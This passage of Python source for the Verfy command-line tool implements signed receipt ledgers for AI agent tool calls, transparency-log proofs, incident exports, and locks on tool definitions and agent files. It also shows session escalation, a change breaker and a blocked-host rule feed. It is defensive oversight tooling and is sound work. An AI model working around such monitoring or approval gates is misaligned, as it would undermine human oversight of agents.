        print(f"{c('VERIFIED', '32;1')}  {res['count']} receipts, signed by {key_id(pub)}, chain intact.  head {res['head']}")
    else:
        print(f"{c('FAILED', '31;1')}  {len(res['errors'])} problem(s) in {res['count']} receipts:")
        for e in res["errors"]:
            print(f"  #{e['index']}  {e['error']}")
    counts = {k: v for k, v in approvals["outcomes"].items() if v}
    if counts:
        tag = c("FAILED", "31;1") if approvals["errors"] else c("CHECKED", "32;1")
        print(f"{tag}  approvals, scored apart from the chain: " + ", ".join(f"{v} {k}" for k, v in counts.items()) + ".")
        if approvals["outcomes"]["verified"]:
            print(f"          {approvals['outcomes']['verified']} team approval(s) signed with a passkey: each signature covers that call's arguments hash.")
        if approvals["outcomes"]["absent"] and not require:
            print("          absent: approved without a passkey (Slack, Telegram or the dashboard); --require-passkey fails on that.")
        for e in approvals["errors"]:
            print(f"  #{e['index']}  {e['error']}")
    return 0 if res["ok"] else 1


def cmd_ledger_hash(args) -> int:
    try:
        value = json.loads(args.value)
    except json.JSONDecodeError as e:
        raise SystemExit(f"verfy ledger hash: not valid JSON: {e}") from None
    print(salted_digest(value, get_key(args.key).hash_salt()))
    return 0


def cmd_ledger_show(args) -> int:
    receipts = read_ledger(_ledger_path(args))
    for r in receipts[-args.n:]:
        a, d, o = r.get("action", {}), r.get("decision", {}), r.get("outcome", {})
        v = d.get("verdict", "?")
        print(f"#{r.get('seq', '?'):<4} {r.get('issued_at', '')[:19]}  {c(v.ljust(5), VCOL.get(v, '0'))} {o.get('status', '').ljust(8)} "
              f"{a.get('server', '')}/{a.get('tool', '')}  {','.join(d.get('rules', []))}")
    if not receipts:
        print("No receipts yet.")
    return 0


def cmd_verify(args) -> int:
    return cmd_ledger_verify(args)


def cmd_scitt_export(args) -> int:
    from .scitt import CoseError, export_document, export_statement
    key = get_key(args.key)
    if args.document:
        try:
            data = export_document(json.loads(Path(args.document).read_text("utf-8")), key, signer=public_from(args.signer) if args.signer else None, issuer=args.issuer)
        except (CoseError, ValueError) as e:
            print(f"verfy scitt: {e}", file=sys.stderr)
            return 1
        out = Path(args.out)
        if out.is_dir():
            out = out / (Path(args.document).stem + ".cose")
        out.write_bytes(data)
        print(f"Wrote one SCITT signed statement (COSE_Sign1) to {out}.")
        return 0
    receipts = [r for r in read_ledger(_ledger_path(args)) if isinstance(r, dict) and r.get("kid") == key.kid]
    if args.last:
        receipts = receipts[-args.last:]
    out = Path(args.out)
    out.mkdir(parents=True, exist_ok=True)
    for r in receipts:
        name = f"{r.get('seq', 0):08d}-{receipt_hash(r)[7:19]}.cose"
        (out / name).write_bytes(export_statement(r, key, issuer=args.issuer))
    print(f"Wrote {len(receipts)} SCITT signed statement(s) (COSE_Sign1) to {out}.")
    return 0


def cmd_scitt_verify(args) -> int:
    from .scitt import CoseError, verify_document, verify_statement
    pub = public_from(args.pub) if args.pub else get_key(args.key).public
    signer = public_from(args.signer) if args.signer else None
    bad = 0
    for f in args.files:
        try:
            data = Path(f).read_bytes()
            if args.document:
                res = verify_document(data, pub, signer=signer)
                d = res["document"]
                print(f"{c('VERIFIED', '32;1')}  {f}  {d['v']} {d.get('id', '')}  iss {res['issuer']}")
                continue
            res = verify_statement(data, pub)
            r = res["receipt"]
            print(f"{c('VERIFIED', '32;1')}  {f}  receipt #{r.get('seq')} {r.get('decision', {}).get('verdict', '?')}  iss {res['issuer']}")
        except CoseError as e:
            bad += 1
            print(f"{c('FAILED', '31;1')}  {f}: {e}")
    return 1 if bad else 0


# ---------------------------------------------------------------- record / share / witness

def _json_arg(text: str | None, flag: str, stdin_used: list[bool]):
    """--args / --result: JSON text, @file or - for standard input (only one of them)."""
    if text is None:
        return None
    if text == "-":
        if stdin_used:
            raise SystemExit("verfy record: only one of --args and --result can read standard input")
        stdin_used.append(True)
        text = sys.stdin.read()
    elif text.startswith("@"):
        text = Path(text[1:]).read_text("utf-8")
    try:
        return json.loads(text)
    except json.JSONDecodeError as e:
        raise SystemExit(f"verfy record: {flag} is not valid JSON: {e}") from None


def cmd_record(args) -> int:
    from .recorder import Recorder
    used: list[bool] = []
    a, res = _json_arg(args.args, "--args", used), _json_arg(args.result, "--result", used)
    session = args.session or os.environ.get("VERFY_SESSION") or "cli"
    rec = Recorder(args.agent, home=verfy_home(), session=session, include_args=args.include_args,
                   upload="off" if args.share else "auto")
    receipt = rec.record(args.action, system=args.system, kind=args.kind, args=a, result=res, status=args.status,
                         approved_by=args.approved_by)
    url = rec.share(receipt, expires_in_days=args.expires_days, label=args.label) if args.share else None
    if args.json:
        print(json.dumps({"receipt": receipt, "share_url": url}, indent=2, ensure_ascii=False))
        return 0
    act = receipt["action"]
    where = f"{act['server']}/{act['tool']}" if act["server"] else act["tool"]
    print(f"Recorded {receipt['id']} (seq {receipt['seq']}): {where} {receipt['outcome']['status']}, signed by {receipt['kid']}")
    if url:
        print(f"Share link: {url}")
    return 0


def _pick_receipt(receipts: list[dict], which: str) -> dict:
    if which == "last":
        return receipts[-1]
    if which.startswith("rcpt_"):
        found = [r for r in receipts if r.get("id") == which]
    else:
        try:
            seq = int(which.lstrip("#"))
        except ValueError:
            raise SystemExit(f"verfy share: {which!r} is not last, a receipt id (rcpt_...) or a seq number") from None
        found = [r for r in receipts if r.get("seq") == seq]
    if not found:
        raise SystemExit(f"verfy share: no receipt {which} in this ledger")
    return found[-1]


def cmd_share(args) -> int:
    from .recorder import Recorder
    if not home_file("key.json").exists():
        raise SystemExit("verfy share: no signing key yet. Run `verfy init`, or record something first.")
    rec = Recorder(home=verfy_home(), upload="off")
    if args.agent:
        url, what = rec.share_agent(expires_in_days=args.expires_days, label=args.label), f"the record of {rec.kid}"
    else:
        receipts = [r for r in read_ledger(rec.ledger_path) if isinstance(r, dict) and r.get("kid") == rec.kid]
        if not receipts:
            raise SystemExit("verfy share: this machine has no receipts yet")
        target = _pick_receipt(receipts, args.receipt)
        url, what = rec.share(target, expires_in_days=args.expires_days, label=args.label), f"receipt {target['id']} (seq {target['seq']})"
    if args.json:
        print(json.dumps({"url": url}))
    else:
        print(f"Anyone with this link can check {what}:\n{url}")
    return 0


def cmd_witness_verify(args) -> int:
    from . import witness
    text = sys.stdin.read() if args.file == "-" else Path(args.file).read_text("utf-8")
    try:
        doc = json.loads(text)
    except json.JSONDecodeError as e:
        raise SystemExit(f"verfy witness verify: not valid JSON: {e}") from None
    if args.key:
        pub = public_from(args.key)
        keys = {witness.witness_kid(pub): pub}
    else:
        try:
            keys = witness.fetch_keys(args.key_url)
        except Exception as e:  # noqa: BLE001
            raise SystemExit(f"verfy witness verify: could not read the witness keys from {args.key_url}: {e}. "
                             "Pass --key with the key instead.") from None
    res = witness.check_proof(doc, keys)
    if args.json:
        print(json.dumps({k: v for k, v in res.items() if k != "statement"}, indent=2))
        return 0 if res["ok"] else 1
    st = res["statement"] if isinstance(res["statement"], dict) else {}
    subject = st.get("subject") if isinstance(st.get("subject"), dict) else {}
    chain = subject.get("chain") if isinstance(subject.get("chain"), dict) else {}
    if res["ok"]:
        print(f"{c('VERIFIED', '32;1')}  Verfy's witness statement is signed by {st.get('kid')} ({st.get('issuer', '?')}, {st.get('issued_at', '?')}).")
    else:
        print(f"{c('FAILED', '31;1')}  {len(res['errors'])} problem(s):")
        for e in res["errors"]:
            print(f"  {e}")
    if st.get("type") == "receipt":
        r = subject.get("receipt") if isinstance(subject.get("receipt"), dict) else {}
        print(f"  receipt  {r.get('hash')}  seq {r.get('seq')} of chain {chain.get('id')}; first reached Verfy {r.get('received_at')}")
        if res["receipt"] is True:
            print("  receipt  the receipt in the file is that one, and its own signature checks with the device key")
    elif st.get("type") == "agent":
        n = (subject.get("counts") or {}).get("receipts") if isinstance(subject.get("counts"), dict) else None
        print(f"  agent    chain {chain.get('id')}: {n} receipts from {chain.get('first_issued_at')} to {chain.get('last_issued_at')}, head seq {chain.get('head_seq')}")
    return 0 if res["ok"] else 1


def _read_json_arg(path: str, what: str):
    text = sys.stdin.read() if path == "-" else Path(path).read_text("utf-8")
    try:
        return json.loads(text)
    except json.JSONDecodeError as e:
        raise SystemExit(f"verfy {what}: not valid JSON: {e}") from None


def cmd_deal_verify(args) -> int:
    from .deals import DealError, verify_deal, witness_deal
    doc = _read_json_arg(args.file, "deal verify")
    if args.online:
        vk = os.environ.get("VERFY_VERIFIER_KEY", "")
        try:
            online = witness_deal(doc, verifier_key=vk, url=args.url)
        except DealError as e:
            raise SystemExit(f"verfy deal verify --online: {e}") from None
    res = verify_deal(doc)
    if args.json:
        print(json.dumps({**res, "online": online} if args.online else res, indent=2))
    elif res["ok"]:
        print(f"{c('VERIFIED', '32;1')}  deal {res['deal']}: offered by {res['offer_kid']}, accepted by {res['accept_kid']}, both signed the same terms.")
    else:
        print(f"{c('FAILED', '31;1')}  deal {res['deal']}:")
        for e in res["errors"]:
            print(f"  {e}")
    if args.online and not args.json:
        for side in ("offer", "accept"):
            s = online.get(side) or {}
            when = s.get("received_at") or "not yet"
            print(f"  {side:6}  reached Verfy {when}" + (f", leaf {s['log_index']} of its public log" if s.get("log_index") is not None else ""))
        if online.get("witness"):
            print(f"  Verfy signed a statement about this deal ({online['witness'].get('kid')}).")
    return 0 if res["ok"] and (not args.online or online.get("ok")) else 1


def _log_client(args):
    from . import tlog
    from .witness import witness_kid
    keys = None
    if getattr(args, "key", None):
        pub = public_from(args.key)
        keys = {witness_kid(pub): pub}
    try:
        return tlog.Log(args.url, keys=keys, home=verfy_home())
    except tlog.LogError as e:
        raise SystemExit(f"verfy log: {e}") from None


def _hash_arg(value: str) -> str:
    """A receipt hash given directly, or the hash of the receipt in a JSON file (or - for standard input)."""
    from .receipts import receipt_hash
    if value.startswith("sha256:"):
        return value
    doc = _read_json_arg(value, "log prove")
    if isinstance(doc, dict) and isinstance(doc.get("receipt"), dict):
        doc = doc["receipt"]
    if not isinstance(doc, dict) or "sig" not in doc:
        raise SystemExit("verfy log prove: give a receipt hash (sha256:...) or a file holding a signed receipt")
    return receipt_hash(doc)


def cmd_log_prove(args) -> int:
    from . import tlog
    log = _log_client(args)
    h = _hash_arg(args.receipt)
    try:
        res = log.prove(h, args.size)
    except tlog.LogError as e:
        if args.json:
            print(json.dumps({"ok": False, "hash": h, "error": str(e)}, indent=2))
        else:
            print(f"{c('FAILED', '31;1')}  {e}")
        return 1
    if args.save:
        Path(args.save).write_text(json.dumps(res["proof"], indent=2) + "\n", "utf-8")
    if args.json:
        print(json.dumps({"ok": True, **{k: v for k, v in res.items() if k != "proof"}}, indent=2))
        return 0
    head = res["head"]
    print(f"{c('VERIFIED', '32;1')}  {h}")
    print(f"  is leaf {res['index']} of Verfy's log of {res['tree_size']} receipts, in the head {head.get('kid')} signed at {head.get('issued_at')}")
    if res["consistency_checks"]:
        print(f"  and that log only added to the {res['consistency_checks']} head(s) this machine saw before")
    return 0


def cmd_log_watch(args) -> int:
    from . import tlog
    log = _log_client(args)
    try:
        res = log.watch()
    except tlog.LogError as e:
        if args.json:
            print(json.dumps({"ok": False, "error": str(e)}, indent=2))
        else:
            print(f"{c('FAILED', '31;1')}  {e}")
        return 1
    if args.json:
        print(json.dumps({"ok": True, **{k: v for k, v in res.items() if k != "head"}}, indent=2))
        return 0
    print(f"{c('OK', '32;1')}  Verfy's log holds {res['tree_size']} receipts (head signed {res['issued_at']} by {res['kid']}).")
    if res["consistency_checks"]:
        print("  It only added to the heads this machine saw before.")
    else:
        print("  This is the first head this machine has seen; later checks compare against it.")
    return 0


def cmd_log_cosign(args) -> int:
    from . import cosign, tlog
    if not home_file("key.json").exists():
        raise SystemExit("verfy log cosign: this machine has no key yet; run verfy init")
    log = _log_client(args)
    try:
        head = log.watch()
        keys_doc = tlog._get(log.transport, tlog.key_url_for(log.url))
        log_vkey = ((keys_doc or {}).get("checkpoint") or {}).get("vkey") if isinstance(keys_doc, dict) else None
        if not log_vkey:
            raise cosign.CosignError("the log's site publishes no checkpoint key")
        note = cosign.fetch_text(log.url + "/checkpoint")
        res = cosign.cosign_log(home=verfy_home(), key=Key.load(home_file("key.json")), log_vkey=log_vkey,
                                checkpoint_note=note, head=head, name=args.name)
    except (tlog.LogError, cosign.CosignError, OSError) as e:
        if args.json:
            print(json.dumps({"ok": False, "error": str(e)}, indent=2))
        else:
            print(f"{c('FAILED', '31;1')}  {e}")
        return 1
    if args.json:
        print(json.dumps({"ok": True, **res}, indent=2))
        return 0
    print(f"{c('COSIGNED', '32;1')}  {res['origin']} at {res['tree_size']} receipts, after checking it only grew.")
    print(f"  saved     {res['file']}")
    print(f"  witness   {res['vkey']}")
    print("  Anyone with that verifier key can check it: verfy log cosigned FILE --witness KEY")
    return 0


def cmd_log_cosigned(args) -> int:
    from datetime import datetime, timezone

    from . import cosign
    try:
        res = cosign.check_cosignature(Path(args.file).read_text("utf-8"), args.witness)
    except (cosign.CosignError, OSError) as e:
        print(f"{c('FAILED', '31;1')}  {e}")
        return 1
    if res["ok"]:
        when = datetime.fromtimestamp(res["time"], timezone.utc).isoformat(timespec="seconds").replace("+00:00", "Z")
        print(f"{c('VERIFIED', '32;1')}  {res['witness']} saw {res['origin']} at {res['tree_size']} receipts on {when}.")
        return 0
    print(f"{c('FAILED', '31;1')}  " + "; ".join(res["problems"]))
    return 1


def cmd_incident_export(args) -> int:
    from . import incident, tlog
    if not home_file("key.json").exists():
        raise SystemExit("verfy incident: this machine has no key yet, so it has no receipts")
    key = Key.load(home_file("key.json"))
    from . import team as teamlib
    attest = (lambda hashes: teamlib.attest_incident(verfy_home(), hashes)) if args.attest else None
    try:
        log = tlog.Log(args.url, home=verfy_home()) if args.prove else None
        pack = incident.build_pack(home_file("ledger.jsonl"), key.public, since=args.since, until=args.until, agent=args.agent,
                                   note=args.note, log=log, attest=attest)
    except (incident.IncidentError, tlog.LogError, teamlib.TeamError) as e:
        raise SystemExit(f"verfy incident: {e}") from None
    text = json.dumps(pack, indent=2, ensure_ascii=False) + "\n"
    if args.output == "-":
        sys.stdout.write(text)
        return 0
    Path(args.output).write_text(text, "utf-8")
    n = len(pack["receipts"])
    proved = f"; {len(pack['log']['proofs'])} with Verfy's log proof" if "log" in pack else ""
    print(f"Wrote {args.output}: {n} receipt(s), seq {pack['receipts'][0]['seq']} to {pack['receipts'][-1]['seq']}{proved}")
    if "log" in pack and pack["log"]["not_in_log"]:
        print(f"  {len(pack['log']['not_in_log'])} receipt(s) are not in Verfy's log yet (run verfy sync, then export again)")
    if "attestation" in pack:
        facts = ((pack["attestation"].get("subject") or {}).get("receipts") or {})
        print(f"  Verfy attests it holds {facts.get('known')} of the {facts.get('count')} receipt(s) for your organization")
    return 0


def cmd_incident_verify(args) -> int:
    from . import incident, tlog, witness
    pack = _read_json_arg(args.file, "incident verify")
    keys = None
    if args.key:
        pub = public_from(args.key)
        keys = {witness.witness_kid(pub): pub}
    elif isinstance(pack, dict) and (isinstance(pack.get("log"), dict) or "attestation" in pack) and not args.offline:
        try:
            keys = tlog.Log(str(pack["log"].get("url") or tlog.DEFAULT_LOG_URL), home=verfy_home()).keys
        except Exception as e:  # noqa: BLE001
            raise SystemExit(f"verfy incident verify: could not read the witness keys: {e}. "
                             "Pass --key, or --offline to skip the log proofs.") from None
    res = incident.verify_pack(pack, keys)
    if args.json:
        print(json.dumps(res, indent=2))
        return 0 if res["ok"] else 1
    if res["ok"]:
        print(f"{c('VERIFIED', '32;1')}  {res['receipts']} receipt(s), seq {res['first_seq']} to {res['last_seq']}: "
              "every signature checks and none is missing.")
        if res["log_checked"]:
            print(f"  {res['in_log']} of them are in Verfy's signed log (earliest head {res['earliest_head']}).")
        if res["attested"]:
            a = res["attested"]
            print(f"  Verfy attests it holds {a.get('known')} of them, received from {a.get('first_received_at')} to {a.get('last_received_at')}.")
    else:
        print(f"{c('FAILED', '31;1')}  {len(res['errors'])} problem(s):")
        for e in res["errors"]:
            print(f"  {e}")
    return 0 if res["ok"] else 1

def cmd_adaptive(args) -> int:
    from . import adaptive
    policy = _hook_policy(os.getcwd())
    home = verfy_home()
    if args.adaptive_cmd == "forget":
        n = adaptive.forget(home, args.what)
        print(f"forgot {n} entr{'y' if n == 1 else 'ies'}")
        return 0
    st = adaptive.status(home, policy)
    if args.json:
        print(json.dumps(st, indent=2))
        return 0
    print(f"Escalation  {st['escalate']}   (a session that tried something blocked needs approval for risky actions)")
    novelty = st["novelty"] if st["novelty"] == "off" else ("asks the first time" if st["warm"] else f"learning ({st['learned']} of {st['warmup']} actions)")
    print(f"Novelty     {novelty}")
    print(f"Learned     {len(st['programs'])} program(s) and {len(st['hosts'])} host(s) from {st['learned']} action(s)")
    if st["programs"]:
        print("  programs  " + ", ".join(st["programs"][:20]) + (" …" if len(st["programs"]) > 20 else ""))
    if st["hosts"]:
        print("  hosts     " + ", ".join(st["hosts"][:20]) + (" …" if len(st["hosts"]) > 20 else ""))
    print(f"Packages    {'asks the first time' if st['packages_mode'] == 'ask' else 'off'}   (npx, uvx, pipx run, dlx; {len(st['packages'])} learned)")
    if st["packages"]:
        print("  packages  " + ", ".join(st["packages"][:20]) + (" …" if len(st["packages"]) > 20 else ""))
    if st["escalated"]:
        print("Sessions under escalation (last hour):")
        for sid, score in st["escalated"].items():
            print(f"  {sid}  {score} point(s)  -> {'blocks' if score >= adaptive.DENY_AT else 'asks'} before anything risky")
    if st["breaker"] == "off":
        print("Breaker     off")
    else:
        print(f"Breaker     asks after {st['breaker_changes']} changes in {st['breaker_minutes']} min or {st['breaker_failures']} failed changes in a row")
        for sid in st["breaker_open"]:
            print(f"  open      {sid}  -> a person approves each change outside this computer")
    return 0

def cmd_rules(args) -> int:
    from . import rulefeed
    home = verfy_home()
    if args.rules_cmd == "auto":
        rulefeed.set_auto(home, args.state == "on")
        print(f"Daily rule-feed refresh is {args.state} on this machine.")
        return 0
    if args.rules_cmd == "update":
        try:
            res = rulefeed.update(home, args.url, trust_key=args.trust_key)
        except rulefeed.FeedError as e:
            if args.json:
                print(json.dumps({"ok": False, "error": str(e)}, indent=2))
            elif not args.quiet:
                print(f"{c('FAILED', '31;1')}  {e}")
            return 1
        if args.json:
            print(json.dumps({"ok": True, **res}, indent=2))
        elif not args.quiet:
            what = "updated to" if res["changed"] else "already at"
            print(f"{c('OK', '32;1')}  Verfy's rule feed {what} version {res['version']}: {res['rules']} rule(s), {res['hosts']} blocked host(s), signed by {res['kid']}.")
        return 0
    data = rulefeed.load(home)
    on = rulefeed.auto(home)
    if args.json:
        print(json.dumps({"feed": data, "auto": on}, indent=2))
        return 0
    if not data:
        print("No rule feed on this machine yet. Run `verfy rules update` (it adds the rules Verfy published since this release).")
    else:
        feed = data["feed"]
        when = time.strftime("%Y-%m-%d %H:%M", time.localtime(data.get("fetched_at", 0)))
        print(f"Rule feed   version {feed['version']} from {data.get('url')}, fetched {when}")
        print(f"            {len(feed['shell'])} rule(s), {len(feed['network_deny'])} blocked host(s); signed by {', '.join(data.get('keys') or [])}")
    print(f"Daily refresh {'on' if on else 'off' if on is False else 'on for machines enrolled with automatic upload'}")
    return 0

def cmd_deal_hash(args) -> int:
    from .canonical import digest
    print(digest(_read_json_arg(args.file, "deal hash")))
    return 0

# ---------------------------------------------------------------- lock

LSTAT = {"ok": "32", "drift": "31;1", "changed": "31;1", "new": "33", "removed": "36", "unpinned": "33"}
RCOL = {"high": "31;1", "medium": "33", "low": "36"}


def print_explain(old: dict | None, new: dict | None) -> dict:
    """Say in words what changed in a tool definition and how risky it looks, before the raw diff."""
    e = locks.explain(old, new)
    print(f"  {c(('risk ' + e['risk']).ljust(11), RCOL[e['risk']])} {e['summary']}")
    for ch in e["changes"]:
        if ch["what"] not in e["summary"]:
            print(f"  {c('-'.ljust(11), '2')} {ch['what']}")
    return e


def _lock_rows(lock: dict, server_filter: str | None = None) -> list[dict]:
    home = verfy_home()
    names = set(lock["servers"])
    for p in (home / "seen").glob("*.json") if (home / "seen").exists() else []:
        try:
            names.add(str(json.loads(p.read_text("utf-8"))["server"]))
        except (ValueError, KeyError, TypeError):
            continue
    names = sorted(names)
    rows = []
    for server in names:
        if server_filter and server != server_filter:
            continue
        seen = locks.load_seen(home, server)
        for row in locks.compare(lock, server, seen.values()):
            rows.append({"server": server, **row})
    return rows


def cmd_lock_status(args) -> int:
    path = lock_file(args)
    try:
        lock = locks.load_lock(path)
    except locks.LockError as e:
        print(f"{c('INVALID', '31;1')}  {path}: {e}")
        return 2
    rows = _lock_rows(lock, args.server)
    if args.json:
        print(json.dumps({"lock": str(path), "digest": locks.lock_digest(lock), "tools": rows}, indent=2))
    else:
        print(f"{c('verfy.lock', '1')}  {path}  ({sum(len(s['tools']) for s in lock['servers'].values())} tools locked)")
        for r in rows:
            print(f"  {c(r['status'].ljust(7), LSTAT[r['status']])} {r['server']}/{r['tool']}  {(r['locked'] or '-')[:19]}  ->  {(r['current'] or '-')[:19]}")
        if not rows:
            print("  Nothing seen yet. Start a server behind `verfy proxy`, or `verfy lock add FILE --server NAME`.")
    return 2 if any(r["status"] == "drift" for r in rows) else (1 if any(r["status"] in ("new", "removed") for r in rows) else 0)


def cmd_lock_diff(args) -> int:
    lock = locks.load_lock(lock_file(args))
    locked = (lock["servers"].get(args.server) or {}).get("tools", {})
    seen = locks.load_seen(verfy_home(), args.server)
    shown = 0
    for name in sorted(set(locked) | set(seen)):
        if args.tool and name not in args.tool:
            continue
        old = locked.get(name, {}).get("definition")
        new = seen.get(name)
        if old is not None and new is not None and tool_pin(old) == tool_pin(new):
            continue
        print(c(f"{args.server}/{name}", "1"))
        print_explain(old, new)
        print(locks.diff(old, new, f"{args.server}/{name}") or f"{args.server}/{name}: removed")
        shown += 1
    if not shown:
        print(f"No differences between verfy.lock and the last definitions seen from `{args.server}`.")
    return 0


def cmd_lock_approve(args) -> int:
    path = lock_file(args)
    seen = locks.load_seen(verfy_home(), args.server)
    if not seen:
        raise SystemExit(f"verfy: nothing seen from `{args.server}` yet; start it behind `verfy proxy` once first")
    lock = locks.load_lock(path)
    locked = (lock["servers"].get(args.server) or {}).get("tools", {})
    todo = [d for name, d in sorted(seen.items()) if (not args.tool or name in args.tool) and locked.get(name, {}).get("digest") != tool_pin(d)]
    if not todo:
        print(f"verfy.lock already matches `{args.server}`.")
        return 0
    for d in todo:
        print(c(f"{args.server}/{d['name']}", "1"))
        print_explain(locked.get(d["name"], {}).get("definition"), d)
        print(locks.diff(locked.get(d["name"], {}).get("definition"), d, f"{args.server}/{d['name']}"))
        report = scan([d], args.server)
        for f in report["tools"][0]["findings"]:
            print(f"  {c(f['severity'].upper().ljust(8), SCOL[f['severity']])} {f['rule']}  {f['message']}")
    if not args.yes:
        if not sys.stdin.isatty():
            raise SystemExit("verfy lock approve: review the diff above, then run again with --yes")
        answer = input(f"Approve {len(todo)} definition(s) for `{args.server}`? [y/N] ").strip().lower()
        if answer not in ("y", "yes"):
            print("Nothing changed.")
            return 1

    def apply(lk: dict) -> None:
        for d in todo:
            locks.pin(lk, args.server, d, "user")
    locks.update(path, apply)
    print(f"Approved {len(todo)} tool definition(s) for `{args.server}` in {path}. Restart the client to see them.")
    return 0


def cmd_lock_add(args) -> int:
    from .scanner import extract_tools
    data = json.loads(Path(args.file).read_text("utf-8"))
    tools = extract_tools(data)
    path = lock_file(args)

    def apply(lk: dict) -> None:
        for t in tools:
            locks.pin(lk, args.server, t, "user")
    locks.update(path, apply)
    print(f"Locked {len(tools)} tool definition(s) for `{args.server}` in {path}.")
    return 0


def cmd_lock_verify(args) -> int:
    path = lock_file(args)
    try:
        lock = locks.load_lock(path)
    except locks.LockError as e:
        print(f"{c('INVALID', '31;1')}  {e}")
        return 2
    print(f"{c('VALID', '32;1')}  {path}: every digest matches its definition. lock digest {locks.lock_digest(lock)}")
    return 0


def _file_rows(locked: dict, current: dict, root: Path, user: bool) -> list[dict]:
    """Compare agent files and explain each new or changed one."""
    rows = agentfiles.compare(locked, current)
    for r in rows:
        if r["status"] not in ("changed", "new"):
            continue
        old = (locked.get(r["path"]) or {}).get("text") if r["status"] == "changed" else None
        new = current[r["path"]].get("text") if "text" in current[r["path"]] else agentfiles.text_of(root / r["path"][2:] if user else root / r["path"])
        r["explain"] = agentfiles.explain_text(old, new, changed=r["status"] == "changed")
    return rows


def _print_file_rows(rows: list[dict], locked: dict, current: dict, show_ok: bool = True) -> None:
    for r in rows:
        if r["status"] == "ok" and not show_ok:
            continue
        e = r.get("explain")
        tail = f"  {c(('risk ' + e['risk']).ljust(11), RCOL[e['risk']])} {e['summary']}" if e and (r["status"] == "changed" or e["risk"] != "low") else ""
        print(f"  {c(r['status'].ljust(7), LSTAT[r['status']])} {r['path']}{tail}")
        old, new = (locked.get(r["path"]) or {}).get("text"), (current.get(r["path"]) or {}).get("text")
        if r["status"] == "changed" and old is not None and new is not None:
            print(agentfiles.diff_text(old, new, r["path"]))


def cmd_lock_files(args) -> int:
    """Pin the instruction files, skills, commands, hook settings and plugins an agent loads."""
    notes: list[str] = []
    if args.user:
        root = Path.home()
        path = agentfiles.user_lock_path(verfy_home())
        try:
            locked = agentfiles.load_user_lock(path)
        except ValueError as e:
            print(f"{c('INVALID', '31;1')}  {e}")
            return 2
        current = agentfiles.snapshot(agentfiles.user_files(root, notes), root, user=True)
    else:
        root = Path(args.root).resolve() if args.root else Path.cwd()
        path = Path(args.lock)
        try:
            locked = locks.load_lock(path).get("files") or {}
        except locks.LockError as e:
            print(f"{c('INVALID', '31;1')}  {path}: {e}")
            return 2
        current = agentfiles.snapshot(agentfiles.project_files(root, notes), root, user=False)
    rows = _file_rows(locked, current, root, args.user)
    todo = [r for r in rows if r["status"] != "ok"]

    if args.update:
        if not todo:
            print(f"{path} already matches every agent file.")
            return 0
        _print_file_rows(todo, locked, current)
        if not args.yes:
            if not sys.stdin.isatty():
                raise SystemExit("verfy lock files --update: review the changes above, then run again with --yes")
            if input(f"Write {len(todo)} change(s) to {path}? [y/N] ").strip().lower() not in ("y", "yes"):
                print("Nothing changed.")
                return 1
        if args.user:
            agentfiles.save_user_lock(path, agentfiles.entries(current, "user", keep_text=True))
        else:
            locks.update(path, lambda lk: lk.__setitem__("files", agentfiles.entries(current, "user", keep_text=True)))
        print(f"Wrote {len(todo)} change(s) to {path}." + ("" if args.user else " Commit it so the pull request shows what changed."))
        return 0

    if args.json:
        print(json.dumps({"scope": "user" if args.user else "project", "lock": str(path), "files": rows, "notes": notes}, indent=2))
    else:
        print(f"{c('Verfy agent files', '1')}  {'~ (user)' if args.user else root} against {path}  ({len(current)} found, {len(locked)} locked)")
        _print_file_rows(rows, locked, current, show_ok=args.all)
        for n in notes:
            print(f"  {c('note', '2')}    {n}")
        if not todo:
            print(f"{c('OK', '32;1')}  {len(rows)} agent files match.")
        elif not locked:
            print(f"Nothing locked yet. Review the files above, then run `verfy lock files{' --user' if args.user else ''} --update`.")
    if any(r["status"] == "changed" for r in rows):
        return 2
    return 1 if todo else 0


def cmd_import(args) -> int:
    """Read another scanner's findings; with --save the gateway enforces the high ones."""
    try:
        rep = imports.report(args.file, args.format)
    except (OSError, imports.ImportFormatError) as e:
        print(f"verfy import: {e}", file=sys.stderr)
        return 3
    saved = imports.save(verfy_home(), rep) if args.save else None
    if args.json:
        print(json.dumps(rep, indent=2, ensure_ascii=False))
    else:
        print(f"{c('Imported', '1')} {len(rep['findings'])} finding(s) from {rep['source']}  ({args.file}, {rep['file_sha256'][:19]})")
        for f in rep["findings"]:
            where = f"{f['server'] or '?'}/{f['tool']}" if f["tool"] else (f["server"] or "?")
            print(f"  {c(f['severity'].upper().ljust(8), SCOL[f['severity']])} {where}  {f['rule']}  {f['message'][:160]}")
        high = rep["summary"]["high"]
        if saved:
            print(f"Saved to {saved}. The Verfy gateway hides the {high} tool finding(s) rated high and denies calls to those tools.")
        elif high:
            print("Run again with --save so the Verfy gateway hides the tools rated high and denies calls to them.")
    return 2 if rep["summary"]["high"] else (1 if rep["summary"]["medium"] else 0)


def _gh(kind: str, msg: str) -> None:
    """A GitHub Actions annotation, printed only when running inside GitHub Actions."""
    if os.environ.get("GITHUB_ACTIONS") == "true":
        msg = msg.replace("%", "%25").replace("\r", "%0D").replace("\n", "%0A")
        print(f"::{kind} title=Verfy Lock::{msg}")


def _md(text: str) -> str:
    """Text that is safe inside a Markdown table cell."""
    return text.replace("|", "\\|").replace("\n", " ")


def _step_summary(rows: list[dict], errors: list[str], path: Path) -> None:
    out = os.environ.get("GITHUB_STEP_SUMMARY")
    if not out:
        return
    bad = [r for r in rows if r["status"] != "ok"]
    lines = ["### Verfy Lock", ""]
    if not bad and not errors:
        lines.append(f"All {len(rows)} tool definitions match `{path}`.")
    else:
        lines += ["| Status | Server / tool | Risk | What changed | Locked | Now |", "| --- | --- | --- | --- | --- | --- |"]
        lines += [f"| {r['status']} | `{r['server']}/{r['tool']}` | {(r.get('explain') or {}).get('risk', '')} | {_md((r.get('explain') or {}).get('summary', ''))} | `{(r['locked'] or '-')[:19]}` | `{(r['current'] or '-')[:19]}` |" for r in bad]
        lines += [f"| error | {_md(e)} | | | | |" for e in errors]
        lines += ["", "Review the change, then run `verfy lock check --update` locally and commit `verfy.lock`."]
    with open(out, "a", encoding="utf-8") as f:
        f.write("\n".join(lines) + "\n")


SARIF_RULES = {
    "VERFY-LOCK-DRIFT": ("A locked tool definition changed", "error"),
    "VERFY-LOCK-NEW": ("A tool or package is not in verfy.lock yet", "warning"),
    "VERFY-LOCK-REMOVED": ("A locked tool is no longer served", "note"),
    "VERFY-LOCK-PACKAGE": ("The server's package changed since it was locked", "error"),
    "VERFY-LOCK-UNPINNED": ("The server is started with no exact package version", "warning"),
    "VERFY-LOCK-FILE": ("A locked agent file changed", "error"),
    "VERFY-LOCK-ERROR": ("A server could not be checked", "error"),
}


